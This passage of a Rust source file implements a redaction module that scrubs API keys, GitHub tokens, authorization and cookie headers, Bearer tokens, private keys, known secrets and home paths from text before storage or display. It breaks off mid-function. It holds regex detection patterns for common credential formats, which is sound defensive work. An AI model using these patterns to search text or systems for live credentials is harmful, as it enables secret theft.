//! Redaction before write, and text length bounds (P2-7).
//!
//! Every externally sourced text must pass through [`Redactor`] before it is written to an event
//! or sent to a subscriber (`docs/contracts/events.md`, "Redaction"). All matching uses the
//! `regex` crate, which guarantees linear-time matching (no backtracking; ADR-0002 APR-3).
//!
//! Limits, to be repeated in any UI or doc that mentions this module:
//!
//! - Redaction is best-effort pattern matching, not perfect secret detection. Never claim that
//!   "all secrets were removed".
//! - [`Redactor::redact_text`] and [`Redactor::redact_json`] are single-chunk functions. A secret
//!   that straddles two streamed chunks is not seen by either call. Callers that coalesce a
//!   stream (P3-5) must keep at least 256 characters of the previous chunk's tail in the scanned
//!   window.
//! - Redacting already redacted text gives the same text (`redact(redact(x)) == redact(x)`).
//!   [`Redactor::redact_text`] returns a fixed point of the whole pipeline: when a pass changes the
//!   text, the rules run again on the (bounded) result until a pass changes nothing. Every rule is
//!   written so that one pass normally suffices; [`MAX_STABILIZE_PASSES`] is only a safety fuse
//!   that bounds the work, not what makes the text converge.
//! - Header-shaped values are found by name (see `docs/contracts/redaction-acceptance.md`). MCP
//!   server headers whose names are not authentication headers (for example `X-Api-Key`) and
//!   environment values are NOT recognized here; P3-4 and P3-5 must not store them at all
//!   (`docs/contracts/events.md`, "Redaction": never stored).

use std::borrow::Cow;
use std::collections::BTreeSet;
use std::path::PathBuf;
use std::sync::LazyLock;

use aho_corasick::AhoCorasick;
use regex::{Regex, RegexBuilder};

/// Version of the rule table below. Later versions may only get stricter.
pub const REDACTION_POLICY_VERSION: u32 = 1;
/// Maximum number of characters (not bytes) of one text field (`RedactedText.maxLength`).
pub const MAX_TEXT_CHARS: usize = 65_536;
/// Maximum JSON nesting depth that is walked; deeper subtrees are replaced (ADR-0002 X-2).
pub const MAX_JSON_DEPTH: usize = 128;
/// Known secrets shorter than this are ignored so common words are not redacted.
pub const MIN_KNOWN_SECRET_LEN: usize = 8;

/// Safety fuse for the re-redaction loop in [`Redactor::redact_text`]. Normal input reaches the
/// fixed point within three passes; the fuse only bounds the work for pathological input.
pub const MAX_STABILIZE_PASSES: usize = 64;

const HEADER_MARKER: &str = "[REDACTED:auth_header]";
const TRUNCATED_MARKER: &str = "[REDACTED:truncated]";

/// A redaction rule that can appear in `redaction.applied_rules`.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, PartialOrd, Ord)]
pub enum RedactionRule {
    ApiKey,
    GithubToken,
    AuthHeader,
    PrivateKey,
    KnownSecret,
    HomePath,
    Truncated,
}

impl RedactionRule {
    /// Stable rule name used in `[REDACTED:<rule>]` and `applied_rules`.
    pub fn as_str(self) -> &'static str {
        match self {
            RedactionRule::ApiKey => "api_key",
            RedactionRule::GithubToken => "github_token",
            RedactionRule::AuthHeader => "auth_header",
            RedactionRule::PrivateKey => "private_key",
            RedactionRule::KnownSecret => "known_secret",
            RedactionRule::HomePath => "home_path",
            RedactionRule::Truncated => "truncated",
        }
    }
}

/// A redacted value plus the set of rules that fired.
#[derive(Debug, Clone, PartialEq)]
pub struct Redacted<T> {
    pub value: T,
    pub applied: BTreeSet<RedactionRule>,
}

/// Rule table version 1. Review this table first: it is the security-relevant part.
struct Patterns {
    /// `-----BEGIN ... PRIVATE KEY-----` through the matching END line, or to end of string.
    private_key: Regex,
    /// Display mode: a BEGIN or END label alone. A key body line may be a command (#149 round 2
    /// review B2), so the body is shown; the label is fixed text that hides nothing that runs.
    private_key_label: Regex,
    /// Header name plus separator (`hdr`) only. Where its value ends is decided by the linear
    /// scanner behind `replace_headers`, not by a regex.
    auth_header_start: Regex,
    /// `Bearer <token>`; the word is kept (`hdr`).
    bearer: Regex,
    /// `…[truncated N chars]` at the very end: the marker `bound_text` appends.
    truncated_tail: Regex,
    github_token: Regex,
    api_key: Regex,
}

// The patterns are compile-time constants and are exercised by the unit tests below, so a failure
// to compile them is a programming error caught in CI, not a runtime condition.
#[allow(clippy::expect_used)]
fn compile(pattern: &str) -> Regex {
    Regex::new(pattern).expect("static redaction pattern must compile")
}

/// Left boundary of a header name or `Bearer`: start of line, any non-word character, or a literal
/// (already escaped) `\n`, `\r`, `\t` sequence, after which `\b` would not hold. It is a consuming
/// group (the regex crate has no lookbehind) that every replacement puts back as `${pre}`.
const PRE: &str = r"(?P<pre>^|[^A-Za-z0-9_]|\\[nrt])";

/// Header name plus separator, kept in the output as `${hdr}`.
/// Names: `Authorization`, `Proxy-Authorization`, `Cookie`, `Set-Cookie` and the CGI forms
/// `HTTP_AUTHORIZATION`, `HTTP_PROXY_AUTHORIZATION`, `HTTP_COOKIE` (case-insensitive).
/// Separators: `name: v`, `name=v`, and with a quoted name (plain or escaped any number of times,
/// `\"`, `\\\"`) `"name": v`, `'name': v`, `('name', v)`, `'name' => v` (PHP, Ruby; also unquoted
/// `name => v`). An opening quote of the value belongs to `hdr`.
const HDR: &str = r#"(?P<hdr>(?:http_)?(?:(?:proxy[-_])?authorization|(?:set[-_])?cookie)(?:(?:\\*["'])[ \t]*(?:=>|[:=,])|[ \t]*(?:=>|[:=]))[ \t]*(?:\\*["'])?)"#;

static PATTERNS: LazyLock<Patterns> = LazyLock::new(|| Patterns {
    private_key: compile(
        r"(?s)-----BEGIN [A-Z ]*PRIVATE KEY(?: BLOCK)?-----.*?(?:-----END [A-Z ]*PRIVATE KEY(?: BLOCK)?-----|\z)",
    ),
    private_key_label: compile(r"-----(?:BEGIN|END) [A-Z ]*PRIVATE KEY(?: BLOCK)?-----"),
    auth_header_start: compile(&format!(r"(?im){PRE}{HDR}")),
    // Token characters include the two placeholders (known secret, private key) so that a token
    // made of, or containing, a secret that was already replaced is still one token. A token that
    // contains a placeholder is redacted whatever its length.
    bearer: compile(&format!(
        r"(?i){PRE}(?P<hdr>Bearer[ \t]+)(?:{TOKEN}{{8,}}|{TOKEN}*[\x{{E000}}\x{{E001}}]{TOKEN}*)"
    )),
    truncated_tail: compile(r"…\[truncated [0-9]+ chars\]\z"),
    github_token: compile(r"gh[pousr]_[A-Za-z0-9]{36,}|github_pat_[A-Za-z0-9_]{22,}"),
    // `sk-ant-...` is covered by the `sk-` alternative because `-` is in its character class.
    api_key: compile(
        r"sk-[A-Za-z0-9_-]{20,}|AKIA[0-9A-Z]{16}|xox[abprs]-[A-Za-z0-9-]{10,}|AIza[0-9A-Za-z_-]{35}",
    ),
});

/// `Bearer` token characters, plus the placeholders below. At least 8 characters are required so
/// that ordinary words (`bearer of bad news`) are not redacted.
const TOKEN: &str = r"[A-Za-z0-9._~+/=\x{E000}\x{E001}-]";

/// Private-use placeholders for the markers that begin with `[`. A header value that starts with
/// `[` is an array to the header rules, so a known secret or private key that was already replaced
/// by `[REDACTED:...]` would hide the rest of the value. The placeholders are ordinary value and
/// token characters while the rules run and become the real markers at the end of the pass.
const PH_KNOWN: char = '\u{E000}';
const PH_KEY: char = '\u{E001}';
const KNOWN_MARKER: &str = "[REDACTED:known_secret]";
const KEY_MARKER: &str = "[REDACTED:private_key]";

/// Markers (and the truncation marker) that this module writes. Known secrets are never matched
/// inside them, otherwise a secret that is a substring of a marker (`REDACTED`) would be replaced
/// again on every pass.
static MARKERS: LazyLock<Regex> = LazyLock::new(|| {
    compile(
        r"\[REDACTED:(?:api_key|github_token|auth_header|private_key|known_secret|home_path|truncated)\]|…\[truncated [0-9]+ chars\]",
    )
});

/// Scrubs secrets, home directories and over-long text from externally sourced text.
///
/// Every externally sourced text must pass through this before it is written to an event.
/// See the module documentation for the single-chunk limit and the "best effort" caveat.
///
/// Invariant: never apply two redactors in sequence. The first one's pattern rules can split a
/// known secret of the second and leave its ends visible (#164 review B1); to add known secrets,
/// build one redactor with [`Redactor::with_extra_known_secrets`].
pub struct Redactor {
    known_ac: Option<AhoCorasick>,
    /// Used only if the combined known-secret regex could not be built (fail closed).
    known_secrets: Vec<String>,
    /// Windows-form home directories (case-insensitive; the drive letter anchors the left side).
    home_win: Option<Regex>,
    /// Unix-form home directories (group `head` is the required left boundary).
    home_unix: Option<Regex>,
}

impl std::fmt::Debug for Redactor {
    // Never print the secrets this value holds.
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("Redactor")
            .field("known_secrets", &self.known_secrets.len())
            .field(
                "home_dirs",
                &(self.home_win.is_some() || self.home_unix.is_some()),
            )
            .finish()
    }
}

impl Redactor {
    /// `known_secrets`: values to scrub verbatim (values shorter than 8 characters are ignored to
    /// avoid redacting common words). `home_dirs`: e.g. `["C:\\Users\\alice", "/home/alice"]`;
    /// Windows-form paths match case-insensitively and accept `\` or `/` as separator.
    pub fn new(known_secrets: &[String], home_dirs: &[PathBuf]) -> Self {
        let (known_ac, known_secrets) = build_known(known_secrets.iter());
        let (home_win, home_unix) = build_home_regexes(home_dirs);
        Self {
            known_ac,
            known_secrets,
            home_win,
            home_unix,
        }
    }

    /// A copy that also scrubs `extra` (same length floor as [`Redactor::new`]). One redactor,
    /// not two in sequence: all known secrets are matched together on the original text, so no
    /// pattern rule of one pass can split a secret of the other.
    pub fn with_extra_known_secrets(&self, extra: &[String]) -> Self {
        let (known_ac, known_secrets) = build_known(self.known_secrets.iter().chain(extra));
        Self {
            known_ac,
            known_secrets,
            home_win: self.home_win.clone(),
            home_unix: self.home_unix.clone(),
        }
    }

    /// Redacts one text field, then bounds it to [`MAX_TEXT_CHARS`] characters (marker included).
    ///
    /// Redaction runs on the full text before truncation, so a secret that crosses the cut point
    /// is removed instead of being left half visible. The result is a fixed point: redacting it
    /// again returns the same text.
    pub fn redact_text(&self, input: &str) -> Redacted<String> {
        self.redact_text_counting(input).0
    }

    /// **Display only, never for events or logs.** For a command the user is asked to approve
    /// (P4-4 approval card, #149 review B1 and round 2 B1–B4): a marker stands for one word at
    /// most and never for whitespace or ``$ ( ) { } ; | & < > \ ' " ` `` — so no marker can hide a
    /// word that runs or turn text that runs into text that looks inert. Hence: a header value is
    /// hidden up to the first such character (or `%`, `!`, `,`, `[`, `]`), and not at all when it
    /// is a scheme word (`Bearer`), a path (`/`, `.`, `~`, `..`) or empty; the `Bearer <token>`
    /// rule and home paths are not applied; a known secret that holds whitespace or one of those
    /// characters is shown; of a private key only the BEGIN and END labels are hidden. GitHub
    /// tokens and API keys are hidden as in [`Redactor::redact_text`], which stays the stored form.
    /// What is shown here may therefore include secrets; the card is held in memory only and the
    /// backend asks the user to reveal the whole input before approving whenever anything was
    /// hidden. The result is bounded like the stored form and is a fixed point.
    pub fn redact_display(&self, input: &str) -> Redacted<String> {
        self.redact_mode(input, Mode::Display).0
    }

    /// [`Redactor::redact_json`] with every string redacted by [`Redactor::redact_display`].
    /// Display only, like it.
    pub fn redact_display_json(&self, value: &serde_json::Value) -> Redacted<serde_json::Value> {
        let mut applied = BTreeSet::new();
        let value = self.walk(value, 0, &mut applied, Mode::Display);
        Redacted { value, applied }
    }

    /// Like [`Redactor::redact_text`], also returning how many rule passes ran (at least one).
    #[doc(hidden)]
    pub fn redact_text_counting(&self, input: &str) -> (Redacted<String>, usize) {
        self.redact_mode(input, Mode::Store)
    }

    fn redact_mode(&self, input: &str, mode: Mode) -> (Redacted<String>, usize) {
        let mut applied = BTreeSet::new();
        let mut current = input.to_owned();
        let mut passes = 0;
        loop {
            passes += 1;
            let next = self.apply_rules(&current, &mut applied, mode);
            let (bounded, cut) = bound_text_within(&next, MAX_TEXT_CHARS);
            if cut {
                applied.insert(RedactionRule::Truncated);
            }
            if bounded == current || passes >= MAX_STABILIZE_PASSES {
                return (
                    Redacted {
                        value: bounded,
                        applied,
                    },
                    passes,
                );
            }
            current = bounded;
        }
    }

    /// All rules except the length bound, one pass.
    fn apply_rules(
        &self,
        input: &str,
        applied: &mut BTreeSet<RedactionRule>,
        mode: Mode,
    ) -> String {
        let p = &*PATTERNS;
        // The placeholders are reserved: a hostile input must not smuggle them in.
        let mut text: String = if input.contains([PH_KNOWN, PH_KEY]) {
            input
                .chars()
                .map(|c| {
                    if c == PH_KNOWN || c == PH_KEY {
                        '\u{FFFD}'
                    } else {
                        c
                    }
                })
                .collect()
        } else {
            input.to_owned()
        };

        // A truncation marker this module appended last time is not part of the data: the header
        // and token rules must not swallow it, so it is set aside and put back at the very end.
        let kept_tail = p
            .truncated_tail
            .find(&text)
            .map(|m| (m.start(), m.as_str().to_owned()));
        let tail = kept_tail.map(|(start, marker)| {
            text.truncate(start);
            marker
        });

        // Known secrets first, on the original text, so no other rule's marker can split one and
        // leave its tail visible.
        self.apply_known(&mut text, applied, mode);
        // Home paths before the header rules: the `~` they produce is a legal `Bearer` token
        // character, so generalizing later would make the second pass differ from the first.
        if mode == Mode::Store {
            for home in [&self.home_win, &self.home_unix].into_iter().flatten() {
                replace_home(home, &mut text, applied);
            }
        }
        // Multi-line private keys next so later rules do not see their body.
        let key = match mode {
            Mode::Store => &p.private_key,
            Mode::Display => &p.private_key_label,
        };
        apply(
            key,
            &mut text,
            &PH_KEY.to_string(),
            RedactionRule::PrivateKey,
            applied,
        );
        replace_headers(&mut text, applied, mode);
        if mode == Mode::Store {
            replace_bearer(&mut text, applied);
        }
        apply(
            &p.github_token,
            &mut text,
            "[REDACTED:github_token]",
            RedactionRule::GithubToken,
            applied,
        );
        apply(
            &p.api_key,
            &mut text,
            "[REDACTED:api_key]",
            RedactionRule::ApiKey,
            applied,
        );
        if text.contains([PH_KNOWN, PH_KEY]) {
            text = text
                .replace(PH_KNOWN, KNOWN_MARKER)
                .replace(PH_KEY, KEY_MARKER);
        }
        if let Some(marker) = tail {
            text.push_str(&marker);
        }
        text
    }

    /// Walks every string value in a JSON tree (keys are left as-is) and redacts it. Subtrees
    /// nested deeper than [`MAX_JSON_DEPTH`] become the string `"[REDACTED:truncated]"`.
    pub fn redact_json(&self, value: &serde_json::Value) -> Redacted<serde_json::Value> {
        let mut applied = BTreeSet::new();
        let value = self.walk(value, 0, &mut applied, Mode::Store);
        Redacted { value, applied }
    }

    fn walk(
        &self,
        value: &serde_json::Value,
        depth: usize,
        applied: &mut BTreeSet<RedactionRule>,
        mode: Mode,
    ) -> serde_json::Value {
        use serde_json::Value;
        if depth > MAX_JSON_DEPTH {
            // A marker that an earlier run left here is kept without reporting the rule again.
            if value.as_str() != Some(TRUNCATED_MARKER) {
                applied.insert(RedactionRule::Truncated);
            }
            return Value::String(TRUNCATED_MARKER.to_owned());
        }
        match value {
            Value::String(s) => {
                let out = self.redact_mode(s, mode).0;
                applied.extend(out.applied);
                Value::String(out.value)
            }
            Value::Array(items) => {
                // `[name, value]` pair of strings, for example `["Authorization", "Basic ..."]`.
                let pair_header = items.len() == 2
                    && items
                        .first()
                        .and_then(Value::as_str)
                        .is_some_and(is_auth_header_name);
                Value::Array(
                    items
                        .iter()
                        .enumerate()
                        .map(|(i, v)| {
                            // Display mode walks it: a whole-value marker would hide words.
                            if pair_header && i == 1 && !is_scalar(v) && mode == Mode::Store {
                                return header_marker_value(v, applied);
                            }
                            self.walk(v, depth + 1, applied, mode)
                        })
                        .collect(),
                )
            }
            Value::Object(map) => {
                // `{"name": "Authorization", "value": "..."}` (ACP `McpServerHttp.headers`).
                let named_header = map.iter().any(|(k, v)| {
                    k.eq_ignore_ascii_case("name") && v.as_str().is_some_and(is_auth_header_name)
                });
                Value::Object(
                    map.iter()
                        .map(|(k, v)| {
                            let header_key = is_auth_header_name(k);
                            let header_value = named_header && k.eq_ignore_ascii_case("value");
                            if (header_key || header_value) && !is_scalar(v) && mode == Mode::Store
                            {
                                // The key (or the sibling `name`) says the whole value (string,
                                // array or object) is a credential.
                                return (k.clone(), header_marker_value(v, applied));
                            }
                            (k.clone(), self.walk(v, depth + 1, applied, mode))
                        })
                        .collect(),
                )
            }
            other => other.clone(),
        }
    }

    fn apply_known(&self, text: &mut String, applied: &mut BTreeSet<RedactionRule>, mode: Mode) {
        let mut spans: Vec<(usize, usize)> = match &self.known_ac {
            // Overlapping matches (secrets that share a prefix or suffix, or a secret that overlaps
            // itself); they are merged below so that no tail of any of them stays visible.
            Some(ac) => ac
                .find_overlapping_iter(text.as_str())
                .map(|m| (m.start(), m.end()))
                .collect(),
            // Fail closed if the automaton could not be built: plain substring search.
            None => naive_spans(text, &self.known_secrets),
        };
        if mode == Mode::Display {
            // One word at most (the merge below joins only overlapping or touching words).
            spans.retain(|&(s, e)| {
                text.get(s..e)
                    .is_some_and(|t| t.chars().all(|c| !breaks_display_word(c)))
            });
        }
        if spans.is_empty() {
            return;
        }
        // Matches that touch one of this module's own markers are skipped (see `MARKERS`).
        let markers: Vec<(usize, usize)> = MARKERS
            .find_iter(text.as_str())
            .map(|m| (m.start(), m.end()))
            .collect();
        if !markers.is_empty() {
            spans.retain(|&(s, e)| {
                let i = markers.partition_point(|&(_, me)| me <= s);
                markers.get(i).is_none_or(|&(ms, _)| ms >= e)
            });
            if spans.is_empty() {
                return;
            }
        }
        spans.sort_unstable();
        let mut out = String::with_capacity(text.len());
        let mut pos = 0;
        let mut iter = spans.into_iter();
        let mut cur = iter.next();
        while let Some((start, mut end)) = cur {
            cur = None;
            for (s2, e2) in iter.by_ref() {
                if s2 <= end {
                    end = end.max(e2);
                } else {
                    cur = Some((s2, e2));
                    break;
                }
            }
            out.push_str(text.get(pos..start).unwrap_or_default());
            out.push(PH_KNOWN);
            pos = end;
        }
        out.push_str(text.get(pos..).unwrap_or_default());
        *text = out;
        applied.insert(RedactionRule::KnownSecret);
    }
}

fn build_known<'a>(
    secrets: impl Iterator<Item = &'a String>,
) -> (Option<AhoCorasick>, Vec<String>) {
    let mut secrets: Vec<String> = secrets
        .filter(|s| s.chars().count() >= MIN_KNOWN_SECRET_LEN)
        .cloned()
        .collect();
    secrets.sort_by(|a, b| b.len().cmp(&a.len()).then_with(|| a.cmp(b)));
    secrets.dedup();
    let known_ac = if secrets.is_empty() {
        None
    } else {
        AhoCorasick::new(&secrets).ok()
    };
    (known_ac, secrets)
}

fn naive_spans(text: &str, secrets: &[String]) -> Vec<(usize, usize)> {
    let mut spans = Vec::new();
    for secret in secrets {
        let mut from = 0;
        while let Some(i) = text.get(from..).and_then(|t| t.find(secret.as_str())) {
            let start = from + i;
            spans.push((start, start + secret.len()));
            from = start
                + text
                    .get(start..)
                    .and_then(|t| t.chars().next())
                    .map_or(1, char::len_utf8);
        }
    }
    spans
}

fn header_marker_value(
    old: &serde_json::Value,
    applied: &mut BTreeSet<RedactionRule>,
) -> serde_json::Value {
    // Running over an earlier result: the value is already the marker, nothing new fired.
    if old.as_str() != Some(HEADER_MARKER) {
        applied.insert(RedactionRule::AuthHeader);
    }
    serde_json::Value::String(HEADER_MARKER.to_owned())
}

/// Header rule: every header name plus separator is kept and its value is replaced by the marker.
/// The regex only finds the name; where the value ends is decided by [`header_value_end`], a
/// linear scan (no regex, no repeated re-scans of the same text). The value of a header that is
/// found inside another header's value extends the outer value if it ends later, so a second
/// header on the same line, whatever junk sits between the two, is never left half visible.
fn replace_headers(text: &mut String, applied: &mut BTreeSet<RedactionRule>, mode: Mode) {
    let re = &PATTERNS.auth_header_start;
    // Bytes the scanners may look at in total. A text that exhausts it is redacted to its end.
    let mut budget = text.len().saturating_mul(16).saturating_add(4096);
    let mut out = String::new();
    let mut last = 0;
    let mut pos = 0;
    while pos <= text.len() {
        let Some(caps) = re.captures_at(text.as_str(), pos) else {
            break;
        };
        let (Some(whole), Some(hdr)) = (caps.get(0), caps.name("hdr")) else {
            break;
        };
        let vstart = hdr.end();
        let mut end = match mode {
            Mode::Store => header_value_end(text, vstart, &mut budget),
            Mode::Display => display_value_end(text, vstart),
        };
        if end <= vstart {
            pos = whole.end().max(pos + 1);
            continue;
        }
        let mut nested = vstart.saturating_sub(1);
        // Display values are single tokens: no structured value to extend.
        while let Some(c2) = re
            .captures_at(text.as_str(), nested)
            .filter(|_| mode == Mode::Store)
        {
            let (Some(p2), Some(h2)) = (c2.name("pre"), c2.name("hdr")) else {
                break;
            };
            if p2.start() >= end {
                break;
            }
            // Only a structured value can end later than the value it sits in (a plain one ends
            // at its own line end, never past `end`); skipping plain ones keeps this loop linear
            // however many headers share a line.
            if matches!(text.as_bytes().get(h2.end()), Some(b'[' | b'{')) {
                end = end.max(header_value_end(text, h2.end(), &mut budget));
            }
            nested = h2.end().saturating_sub(1).max(nested + 1);
        }
        out.push_str(text.get(last..vstart).unwrap_or_default());
        out.push_str(HEADER_MARKER);
        last = end;
        pos = end;
    }
    if last > 0 {
        out.push_str(text.get(last..).unwrap_or_default());
        if out != *text {
            *text = out;
            applied.insert(RedactionRule::AuthHeader);
        }
    }
}

/// End (exclusive) of the header value that starts at `start`; `start` itself when the value is
/// empty. A value that starts with `[` or `{` is structured (array, object, tuple): it runs to the
/// matching close and then to the end of that line, across line breaks while still open. Anything
/// else is a plain value to the end of the line.
fn header_value_end(text: &str, start: usize, budget: &mut usize) -> usize {
    let bytes = text.as_bytes();
    match bytes.get(start) {
        None | Some(b'\r' | b'\n') => start,
        Some(b'[' | b'{') => [(true, true), (false, true), (true, false), (false, false)]
            .into_iter()
            .map(|(honor, reset)| scan_structured(bytes, start, honor, reset, budget))
            .max()
            .unwrap_or(bytes.len()),
        Some(_) => {
            let mut i = start;
            while let Some(&c) = bytes.get(i) {
                if c == b'\n' || c == b'\r' {
                    return i;
                }
                if *budget == 0 {
                    return bytes.len();
                }
                *budget -= 1;
                i += 1;
            }
            bytes.len()
        }
    }
}

/// What the redaction is for: stored text (events, logs) or the approval card's display.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Mode {
    Store,
    Display,
}

/// Authorization schemes whose credential follows after a space (`Authorization: Bearer x`).
const SCHEMES: &[&str] = &["bearer", "basic", "digest", "token", "negotiate", "ntlm"];

/// A character a display marker never stands for (#149 round 2): whitespace and the characters
/// that make a shell run, expand or group something.
fn breaks_display_word(c: char) -> bool {
    c.is_whitespace() || "$(){};|&<>\\'\"`".contains(c)
}

/// A character of a token-shaped header value in display mode: printable ASCII that neither
/// [`breaks_display_word`] nor is `%`, `!` (cmd and history expansion), `,`, `[` or `]` (or a
/// placeholder of this module).
fn is_display_value_char(c: char) -> bool {
    c == PH_KNOWN
        || c == PH_KEY
        || (c.is_ascii_graphic() && !breaks_display_word(c) && !"%!,[]".contains(c))
}

/// Display mode: end (exclusive) of the header value at `start`, one token, never past a
/// character that is not [`is_display_value_char`]. `start` (nothing hidden) when that token is
/// a scheme word (the credential would be the next word, which may be what runs) or a path.
fn display_value_end(text: &str, start: usize) -> usize {
    let len: usize = text
        .get(start..)
        .unwrap_or_default()
        .chars()
        .take_while(|&c| is_display_value_char(c))
        .map(char::len_utf8)
        .sum();
    let word = text.get(start..start + len).unwrap_or_default();
    let scheme = SCHEMES.iter().any(|s| word.eq_ignore_ascii_case(s));
    let path = word.starts_with(['/', '.', '~']) || word.contains("..");
    if scheme || path {
        start
    } else {
        start + len
    }
}

/// One pass over a structured value. Brackets and braces are counted outside quoted strings; once
/// the opening one is closed the rest of the line is plain text (a stray quote there hides
/// nothing). The text may be JSON escaped one or more times (`[\"a]b\"]`), where every quote is
/// preceded by backslashes, and a string element may contain a real line break (`'a<LF>]'`, triple
/// quotes), so the caller runs this in four modes (honoring or ignoring backslash escapes,
/// resetting or keeping the quote state at a line break) and takes the largest end: more is
/// redacted, never less. All modes draw on the same `budget`.
fn scan_structured(
    bytes: &[u8],
    start: usize,
    honor_escapes: bool,
    reset_quote_at_eol: bool,
    budget: &mut usize,
) -> usize {
    let mut depth = 0usize;
    let mut opened = false;
    // Open string: its quote character and whether it is a triple-quoted one (`'''`, `"""`), which
    // only the same three quotes end; a single quote, a bracket or a line break inside it change
    // nothing.
    let mut quote: Option<(u8, bool)> = None;
    let mut skip = 0usize;
    let mut backslashes = 0usize;
    for (i, &c) in bytes.iter().enumerate().skip(start) {
        if *budget == 0 {
            return bytes.len();
        }
        *budget -= 1;
        if skip > 0 {
            // second and third quote of a triple quote, already handled
            skip -= 1;
            backslashes = 0;
            continue;
        }
        if c == b'\n' || c == b'\r' {
            if reset_quote_at_eol {
                quote = None;
            }
            if opened && depth == 0 {
                return i;
            }
        } else if opened && depth == 0 {
            // rest of the line after the value closed
        } else {
            let escaped = honor_escapes && backslashes % 2 == 1;
            let triple_at = |q: u8| bytes.get(i + 1) == Some(&q) && bytes.get(i + 2) == Some(&q);
            if let Some((q, triple)) = quote {
                if c == q && !escaped {
                    if !triple {
                        quote = None;
                    } else if triple_at(q) {
                        // TOML: the content may end in one or two quotes (`'''a''''`), so the
                        // string ends at the end of the whole run of this quote character and
                        // the last three of them are the delimiter.
                        let run = bytes
                            .get(i..)
                            .map_or(0, |t| t.iter().take_while(|&&b| b == q).count());
                        quote = None;
                        skip = run - 1;
                    }
                }
            } else if (c == b'"' || c == b'\'') && !escaped {
                let triple = triple_at(c);
                quote = Some((c, triple));
                if triple {
                    skip = 2;
                }
            } else if c == b'[' || c == b'{' {
                depth += 1;
                opened = true;
            } else if c == b']' || c == b'}' {
                depth = depth.saturating_sub(1);
            }
        }
        backslashes = if c == b'\\' { backslashes + 1 } else { 0 };
    }
    bytes.len()
}

/// `Bearer <token>` with the word kept. A token that ends in `<boundary>bearer` followed by a
/// space and another token is really two credentials (`Bearer x/Bearer SECRET`); the redaction
/// continues through the following token(s).
fn replace_bearer(text: &mut String, applied: &mut BTreeSet<RedactionRule>) {
    let re = &PATTERNS.bearer;
    let is_token = |c: char| {
        c.is_ascii_alphanumeric() || "._~+/=-".contains(c) || c == PH_KNOWN || c == PH_KEY
    };
    let mut out = String::new();
    let mut last = 0;
    let mut pos = 0;
    let mut changed = false;
    while pos <= text.len() {
        let Some(caps) = re.captures_at(text.as_str(), pos) else {
            break;
        };
        let (Some(whole), Some(pre), Some(hdr)) = (caps.get(0), caps.name("pre"), caps.name("hdr"))
        else {
            break;
        };
        let mut end = whole.end();
        let mut token_start = hdr.end();
        loop {
            let ends_with_bearer = end >= token_start + 6
                && text
                    .get(end - 6..end)
                    .is_some_and(|w| w.eq_ignore_ascii_case("bearer"))
                && text
                    .get(..end - 6)
                    .and_then(|t| t.chars().next_back())
                    .is_none_or(|c| !(c.is_ascii_alphanumeric() || c == '_'));
            if !ends_with_bearer {
                break;
            }
            let rest = text.get(end..).unwrap_or_default();
            let spaces = rest.len() - rest.trim_start_matches([' ', '\t']).len();
            let token_len: usize = rest
                .get(spaces..)
                .unwrap_or_default()
                .chars()
                .take_while(|&c| is_token(c))
                .map(char::len_utf8)
                .sum();
            if spaces == 0 || token_len == 0 {
                break;
            }
            token_start = end + spaces;
            end = token_start + token_len;
        }
        if end <= hdr.end() || pre.start() < last {
            break;
        }
        out.push_str(text.get(last..pre.start()).unwrap_or_default());
        out.push_str(pre.as_str());
        out.push_str(hdr.as_str());
        out.push_str(HEADER_MARKER);
        last = end;
        pos = end;
        changed = true;
    }
    if changed {
        out.push_str(text.get(last..).unwrap_or_default());
        if out != *text {
            *text = out;
            applied.insert(RedactionRule::AuthHeader);
        }
    }
}

fn apply(
    re: &Regex,
    text: &mut String,
    replacement: &str,
    rule: RedactionRule,
    applied: &mut BTreeSet<RedactionRule>,
) {
    let replaced = match re.replace_all(text.as_str(), replacement) {
        Cow::Owned(s) => Some(s),
        Cow::Borrowed(_) => None,
    };
    if let Some(s) = replaced {
        if s != *text {
            *text = s;
            applied.insert(rule);
        }
    }
}

fn is_scalar(v: &serde_json::Value) -> bool {
    matches!(
        v,
        serde_json::Value::Null | serde_json::Value::Bool(_) | serde_json::Value::Number(_)
    )
}

/// Replaces every home directory match by `~` without consuming the character that follows it
/// (`tail`) or the one before it (`head`): the search resumes at the start of `tail`, so a path
/// directly followed by another path, and chains of any length, are handled in a single pass.
fn replace_home(re: &Regex, text: &mut String, applied: &mut BTreeSet<RedactionRule>) {
    let mut out = String::new();
    let mut last = 0;
    let mut pos = 0;
    let mut changed = false;
    while pos <= text.len() {
        let Some(caps) = re.captures_at(text.as_str(), pos) else {
            break;
        };
        let Some(whole) = caps.get(0) else { break };
        let start = caps.name("head").map_or(whole.start(), |h| h.end());
        let end = caps.name("tail").map_or(whole.end(), |t| t.start());
        if end <= start || start < last {
            break;
        }
        out.push_str(text.get(last..start).unwrap_or_default());
        out.push('~');
        last = end;
        pos = end;
        changed = true;
    }
    if changed {
        out.push_str(text.get(last..).unwrap_or_default());
        if out != *text {
            // (A home directory configured as `~` is replaced by the same text: no change.)
            *text = out;
            applied.insert(RedactionRule::HomePath);
        }
    }
}

fn is_auth_header_name(key: &str) -> bool {
    let norm = key.trim().to_ascii_lowercase().replace('_', "-");
    let name = norm.strip_prefix("http-").unwrap_or(&norm);
    matches!(
        name,
        "authorization" | "proxy-authorization" | "cookie" | "set-cookie"
    )
}

/// Builds the (Windows-form, Unix-form) home directory regexes. A match must end at a path
/// separator, end of text or any other non-name character, so `/home/alice2` is not treated as
/// `/home/alice`. Unix paths also need a left boundary so `/mnt/home/alice` is left alone.
/// Windows separators match one or more `\` or `/`, which covers JSON-escaped `C:\\Users\\alice`.
/// From a Windows home `C:\Users\alice` the Git Bash form `/c/Users/alice` and the WSL form
/// `/mnt/c/Users/alice` are derived as well (case-insensitive). A `file://` prefix counts as a left
/// boundary, so `file:///home/alice/x` is generalized too.
fn build_home_regexes(home_dirs: &[PathBuf]) -> (Option<Regex>, Option<Regex>) {
    let mut win: Vec<String> = Vec::new();
    let mut unix: Vec<String> = Vec::new();
    for dir in home_dirs {
        let raw = dir.to_string_lossy();
        let trimmed = raw.trim_end_matches(['\\', '/']);
        if trimmed.is_empty() {
            continue;
        }
        let windows_form = trimmed.contains('\\') || trimmed.chars().nth(1) == Some(':');
        if windows_form {
            let body = trimmed
                .split(['\\', '/'])
                .map(regex::escape)
                .collect::<Vec<_>>()
                .join(r"[\\/]+");
            win.push(format!("(?i:{body})"));
            // Derived Unix-style forms of a drive-letter path.
